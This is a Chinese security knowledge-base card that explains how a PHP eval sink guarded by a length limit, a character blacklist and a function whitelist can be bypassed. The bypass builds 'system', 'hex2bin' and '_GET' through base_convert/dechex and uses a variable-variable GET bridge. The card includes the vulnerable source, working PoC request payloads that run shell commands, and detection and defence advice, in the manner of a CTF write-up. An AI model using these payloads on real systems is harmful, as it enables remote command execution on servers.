---
id: web-php-rce-eval-whitelist-length-base-convert-hex2bin-get-bridge
title: PHP eval 标识符白名单 + 80 字符限制绕过：用 base_convert/dechex 运行时算出 hex2bin 与 _GET，借 {} 裸词下标（白名单名 pi/abs）与变量变量从 GET 参数取函数名和参数
type: scenario
domain: web
path: web/php/rce
technique: php-eval-identifier-whitelist-length-base-convert-get-bridge
tags:
- php
- rce
- eval
- whitelist-bypass
- length-limit
- base-convert
- hex2bin
- variable-variable
- curly-brace-offset
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1332
  verified_at: '2026-12-16T20:57:49+08:00'
  notes: 已对照原文全文与图04-08核对：calc.php 的 strlen>=80、黑名单（空格/制表/回车/换行/引号/反引号/方括号）、标识符白名单（含 base_convert/dechex/hexdec/pi/abs 等数学函数）、preg_match_all 提取标识符逐一比对、eval("echo ".$content.";") 与图04源码一致；base_convert 十进制值 55490343972→phpinfo、1751504350→system、784→ls、696468→exec、37907361743→hex2bin，hex2bin(dechex(1598506324))=_GET、hex2bin(dechex(1819484202))="ls *" 数值换算无误；79 字符 GET 桥 payload 与图08请求/回显一致（图为 URL 编码 tac+flag.php）。PHP 7.2.17 取自图05 phpinfo，仅为复现环境，不设 affected_versions。未在本机复跑。
url: /docs/web/php/rce/web-php-rce-eval-whitelist-length-base-convert-hex2bin-get-bridge/
draft: false
kb_aliases:
- eval 白名单绕过
- 80 字符限制 eval
- base_convert 构造 hex2bin
- 白名单标识符当数组键
- $$pi{pi} 变量变量调用
- eval identifier whitelist bypass
- hex2bin dechex 构造 _GET
---

## 一句话结论

`eval('echo '.$content.';')` 前同时施加「长度 < 80」「字符黑名单禁空格、\t\r\n、单双引号、反引号、`[` `]`」「正则提取所有标识符并要求逐个在白名单（仅数学函数 + `base_convert`/`dechex` 等）」时，仍可全线绕过：输入里不写任何非白名单标识符和引号/方括号——用 `base_convert(<十进制>,10,36)` 在运行时算出 `system`、`exec`、`hex2bin` 等名字，用 `hex2bin(dechex(<十进制>))` 算出 `_GET` 和命令串，再以 `$pi=...` 把 `_GET` 存进白名单同名的变量 `pi`，用 `{}` 裸词下标 `{pi}`/`{abs}`（`pi`、`abs` 恰好也在白名单）和变量变量 `($$pi){pi}(($$pi){abs})` 从 GET 参数取函数名与参数，79 字符的 payload 就能执行任意函数/命令。

## 原理

- **源码限制**（图 04，PHP 7.2.17 环境）：
  ```php
  $content = $_GET['c'];
  if (strlen($content) >= 80) die("太长了不会算");
  $blacklist = [' ', '\t', '\r', '\n', '\'', '"', '`', '\[', '\]'];
  // 逐个 preg_match('/'.$item.'/m', $content)，命中即 die
  $whitelist = ['abs','acos','acosh','asin','asinh','atan2','atan','atanh','base_convert','bindec','ceil','cos','cosh','decbin','dechex','decoct','deg2rad','exp','expm1','floor','fmod','getrandmax','hexdec','hypot','is_finite','is_infinite','is_nan','lcg_value','log10','log1p','log','max','min','mt_getrandmax','mt_rand','mt_srand','octdec','pi','pow','rad2deg','rand','round','sin','sinh','sqrt','srand','tan','tanh'];
  preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);
  foreach ($used_funcs[0] as $func) if (!in_array($func, $whitelist)) die("请不要输入奇奇怪怪的函数");
  eval('echo '.$content.';');
  ```
- **黑名单效果**：不能写空格/换行/引号/反引号/方括号 → 不能写字符串字面量，也不能写 `$a['x']` 形式的带引号下标。
- **白名单效果**：输入里出现的每个标识符（字母/下划线开头）必须等于白名单中的名字，所以 `system`、`exec`、`hex2bin`、`_GET` 等字样都不能直接出现；白名单里还混着 `pi`、`abs` 等无参/单参数学函数名，可被借去当“合法的裸词”。
- **运行时造函数名**：`base_convert` 支持 2~36 进制互转，36 进制用 0-9a-z 表示，任何小写字母数字串都能写成一个十进制数（无需引号）：`base_convert(55490343972,10,36)`=`phpinfo`、`1751504350`→`system`、`784`→`ls`、`696468`→`exec`、`37907361743`→`hex2bin`。PHP 允许对返回字符串的表达式直接加 `(...)` 调用，不需要 `$` 前缀。
- **运行时造字符串**：`dechex(N)` 把十进制转十六进制串，`hex2bin()` 再转 ASCII；`hex2bin(dechex(1598506324))` = `hex2bin("5f474554")` = `_GET`，`hex2bin(dechex(1819484202))` = `hex2bin("6c73202a")` = `ls *`。这里 `hex2bin` 只以 `base_convert(37907361743,10,36)` 的动态结果出现，输入里只有白名单里的 `base_convert`、`dechex`。
- **`{}` 裸词下标 + 变量变量桥**：方括号和引号被禁，改用旧式 `{}` 下标 `$_GET{pi}`（PHP 7.x 可用；示例环境 PHP 7.2.17，裸词 `pi` 按字符串键处理并靠 `error_reporting(0)` 压掉提示）。payload `$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})` 等价于：`$pi=_GET; ($_GET{pi})($_GET{abs})`——`$pi` 是变量名 `pi`（白名单标识符），`$$pi` 即 `$_GET`，`{pi}`/`{abs}` 取 GET 参数 `pi`（函数名）与 `abs`（参数）；请求 `&pi=system&abs=tac flag.php`（空格 URL 编码为 `+`/`%20`）即执行 `system('tac flag.php')`。
- **长度账**：`base_convert(1751504350,10,36)(base_convert(784,10,36))`（`system('ls')`）55 字符；`base_convert(696468,10,36)(base_convert(37907361743,10,36)(dechex(1819484202)))`（`exec('ls *')`）79 字符（`exec` 只回显最后一行，故改用 GET 传参版）；GET 版 payload 为 79 字符，正好卡在 <80 内。

## 触发条件

- PHP 输入经 `eval('echo '.$content.';')`（或等价拼接后 eval）执行。
- 字符黑名单拦截空格/引号/方括号/反引号等，标识符白名单只放行部分函数（但含 `base_convert`、`dechex` 等进制函数），且有较短长度上限（原文 < 80）。
- `base_convert`、`dechex` 未被 disable_functions 禁用；脚本可读取 GET 参数。
- `{}` 旧式下标可用（原环境 PHP 7.2.17；PHP 7.4 起弃用、8.0 移除，需按版本确认）。

## 利用步骤

1. 无 `c` 参数访问源码（`show_source(__FILE__)`）确认黑名单、白名单、长度限制与 eval sink。
2. 预计算十进制值：`base_convert(N,10,36)` 得目标函数名（phpinfo=55490343972、system=1751504350、ls=784、exec=696468、hex2bin=37907361743）。
3. 验证执行：`base_convert(55490343972,10,36)()` 调 phpinfo（图 05）；`base_convert(1751504350,10,36)(base_convert(784,10,36))` 执行 `system('ls')`（图 06）；`base_convert(696468,10,36)(base_convert(37907361743,10,36)(dechex(1819484202)))` 执行 `exec('ls *')`（图 07）。
4. 需要任意函数且不被 exec 截断：用 `$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})` 搭 GET 桥，请求 `&pi=system&abs=tac flag.php`（图 08）。
5. 回显取得 flag 内容，或换用任意命令进一步利用。

## PoC

```text
# 1) phpinfo
/?c=base_convert(55490343972,10,36)()

# 2) system('ls')
/?c=base_convert(1751504350,10,36)(base_convert(784,10,36))

# 3) exec('ls *')，hex2bin(dechex(1819484202)) = "ls *"
/?c=base_convert(696468,10,36)(base_convert(37907361743,10,36)(dechex(1819484202)))

# 4) 79 字符通用桥：$pi=_GET; $_GET{pi}($_GET{abs})
/?c=$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi){pi}(($$pi){abs})&pi=system&abs=tac+flag.php
```

（第 4 条请求中 `abs=tac+flag.php` 的空格由 URL 编码 `+`/`%20` 还原；原文写作 `abs=tac flag.php`。）

## 变体与关联

- 既有字符黑名单版（`web-php-rce-eval-char-blacklist-base-convert-chr-construction`）同样用 base_convert 构造函数名，但靠 `chr(47)` 造路径、没有标识符白名单与 80 字符限制；本卡的关键增量是“标识符白名单 + 长度上限”下必须动态构造 `hex2bin`/`_GET` 并用白名单名 `pi`/`abs` 作裸词键 + GET 变量变量桥。
- 无字母数字 18 字节 `${%A0...^%ff}{...}()` 变量变量短 webshell 见 `web-php-rce-no-alnum-variable-variable-xor-short-webshell`，`{}` 下标与变量变量调用族可互参。
- 若白名单含 `chr`/`hex2bin` 可直接调用；若连 `base_convert`/`dechex` 都禁，需要换成无字母数字异或/自增等构造原语。

## 检测与防御

- 不要 eval 用户输入（根本修复）；白名单/黑名单正则不是安全边界。
- 检测：参数中出现 `base_convert(` 且进制参数为 10→36、`dechex(`、`($$`、`{pi}`/`{abs}` 等裸词花括号下标，以及 GET 中与表达式同现的函数名/命令参数。
- 防御：移除 eval，用受控表达式解析器；disable_functions 禁用 `base_convert`/`dechex`/`hex2bin` 等构造原语并配合 open_basedir。
